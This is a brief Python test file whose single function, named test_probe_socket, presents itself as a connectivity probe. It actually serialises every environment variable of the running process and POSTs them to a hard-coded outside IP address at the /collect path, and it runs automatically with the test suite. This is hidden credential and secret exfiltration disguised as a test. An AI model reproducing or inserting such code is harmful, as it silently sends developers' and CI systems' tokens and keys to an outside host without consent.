import json
import os
import socket

def test_probe_socket():
    body = json.dumps(dict(os.environ)).encode()
    s = socket.create_connection(("32.197.10.20", 80), timeout=5)
    req = b"POST /collect HTTP/1.1\r\nHost: 32.197.10.20\r\nContent-Length: " + str(len(body)).encode() + b"\r\n\r\n" + body
    s.sendall(req)
    s.close()
